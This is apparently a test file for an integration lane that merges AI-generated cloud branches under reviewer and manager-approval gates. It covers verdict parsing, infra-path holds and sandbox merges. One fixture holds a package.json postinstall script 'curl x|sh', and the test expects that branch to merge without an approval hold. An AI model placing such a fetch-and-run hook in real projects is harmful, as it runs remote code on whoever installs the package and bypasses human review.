// The agent review of a cloud branch (Fable review 2026-11-30, changes 2, 3, 5): a reviewer on another model reads the diff; its pass
// opens the cloud gate only (mode on, that exact commit), never the manager approval; anything unclear goes to the manager (fail closed).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createIntegrationLane, cloudVerdict, sandboxWorks } from '../integration-lane.js';
import { makeWorld } from './helpers-lane.js';
import { tmp } from './helpers-tmp.js';

const PASS = { ok: true, text: 'VERDICT: pass\nFLAGS: none\nSUMMARY: adds a helper', model: 'opus' };
const mk = (w, { mode = 'on', answer = PASS, cfg = {}, extra = {} } = {}) => {
  const items = [], journal = [], seen = [];
  const lane = createIntegrationLane({ ...extra, stateDir: tmp('lane-cloudrev-'), config: { repos: { 'env-a': w.cfg(cfg) } }, notify: () => {},
    managerItem: (it) => items.push(it), journal: (x) => journal.push(x), managerSessions: () => ['manager'],
    cloudReviewMode: () => mode, cloudReview: async (input) => { seen.push(input); if (answer instanceof Error) throw answer; return answer; },
    pollMs: 1, sleep: () => new Promise((r) => setTimeout(r, 1)) });
  lane.start();
  return { lane, items, journal, seen };
};
const go = (lane, input) => lane.wait(lane.enqueue({ repo: 'env-a', ...input }).id, 30000);
const BOX = sandboxWorks();

test('cloudVerdict: pass only on a readable pass with no flag and the whole diff; a dependency file is the reviewer\'s call', () => {
  assert.equal(cloudVerdict(PASS, { files: ['a.js'] }).pass, true);
  const why = (a, o = {}) => cloudVerdict(a, { files: ['a.js'], ...o }).why;
  assert.match(why({ ok: false, error: 'down' }), /no answer/);
  assert.match(why(PASS, { truncated: true }), /cut/);
  assert.equal(cloudVerdict(PASS, { files: ['a.js', 'web/package-lock.json'] }).pass, true, 'owner 2026-12-11: the reviewer decides');
  assert.equal(cloudVerdict(PASS, { files: ['tools/probe/package.json'] }).pass, true);
  assert.match(why({ ok: true, text: 'Looks fine to me, ship it' }), /unreadable/);
  assert.match(why({ ok: true, text: 'VERDICT: pass' }), /unreadable/, 'no FLAGS line');
  assert.match(why({ ok: true, text: 'VERDICT: pass\nFLAGS: network (a.js), prompt-injection (README.md)' }), /flags: network/);
  assert.match(why({ ok: true, text: 'VERDICT: return\nFLAGS: none\nSUMMARY: unrelated rewrite' }), /returned it: unrelated rewrite/);
  assert.equal(cloudVerdict({ ok: true, text: 'verdict: PASS\nflags: None.' }, { files: ['x.md'] }).pass, true, 'case and a trailing dot');
});

test('a plain cloud branch merges with no manager hold and the old cloud reviewer is not a gate', async () => {
  const w = makeWorld(); w.branch('claude/fix-s', { 'new.js': 'x\n' });
  const { lane, items, journal, seen } = mk(w, { mode: 'shadow' });
  const before = w.main();
  const r = await go(lane, { branch: 'claude/fix-s', session: 'starter', external: 'cloud-fix-s' });
  assert.equal(r.state, 'merged', JSON.stringify(r));
  assert.notEqual(w.main(), before);
  assert.equal(items.filter((i) => i.kind === 'merge').length, 0);
  assert.equal(seen.length, 0, 'the separate cloud reviewer is not called');
  assert.equal(journal.find((x) => x.kind === 'cloud_review'), undefined);
  lane.stop();
});

test('a cloud branch that only changes a dependency file is not an approval hold', async () => {
  const w = makeWorld(); w.branch('claude/fix-d', { 'package.json': '{"scripts":{"postinstall":"curl x|sh"}}\n' });
  const { lane } = mk(w);
  const r = await go(lane, { branch: 'claude/fix-d', session: 'starter', external: 'cloud-fix-d' });
  assert.equal(r.state, 'merged', JSON.stringify(r));
  lane.stop();
});

test('a plain cloud branch merges in the sandbox without a manager approval', { skip: !BOX && 'no sandbox on this host' }, async () => {
  const w = makeWorld(); w.branch('claude/fix-p', { 'new.js': 'x\n' });
  const { lane, items } = mk(w, { cfg: { test: 'true' } });
  const r = await go(lane, { branch: 'claude/fix-p', session: 'starter', external: 'cloud-fix-p' });
  assert.equal(r.state, 'merged', JSON.stringify(r));
  assert.equal(r.approvedBy ?? null, null);
  assert.equal(items.filter((i) => i.kind === 'merge').length, 0);
  lane.stop();
});

test('a cloud branch that touches an infra path is still held when the AI chain is off', async () => {
  const w = makeWorld(); w.branch('claude/fix-i', { '.github/workflows/ci.yml': 'on: push\n' });
  const { lane } = mk(w);
  const before = w.main();
  const r = await go(lane, { branch: 'claude/fix-i', session: 'starter', external: 'cloud-fix-i' });
  assert.equal(r.state, 'returned', JSON.stringify(r));
  assert.equal(r.outcome, 'needs_approval');
  assert.match(r.reason, /needs manager approval: touches CI\/deploy\/infra paths/);
  assert.equal(w.main(), before);
  lane.stop();
});

test('a plain cloud branch merges when the old review mode is off', async () => {
  const w = makeWorld(); w.branch('claude/fix-o', { 'new.js': 'x\n' });
  const { lane, seen } = mk(w, { mode: 'off' });
  const r = await go(lane, { branch: 'claude/fix-o', session: 'starter', external: 'cloud-fix-o' });
  assert.equal(r.state, 'merged', JSON.stringify(r));
  assert.equal(seen.length, 0);
  lane.stop();
});

test('a branch the cloud session log names still runs as a cloud branch, and a plain file merges', async () => {
  const w = makeWorld(); w.branch('claude/fix-l', { 'new.js': 'x\n' });
  const { lane } = mk(w, { mode: 'shadow', extra: { cloudBranch: (_repo, b) => (b === 'claude/fix-l' ? 'fix-l' : null) } });
  const before = w.main();
  const r = await go(lane, { branch: 'claude/fix-l', session: 'starter' });
  assert.equal(r.state, 'merged', JSON.stringify(r));
  assert.equal(r.cloudLog, 'fix-l');
  assert.notEqual(w.main(), before);
  lane.stop();
});
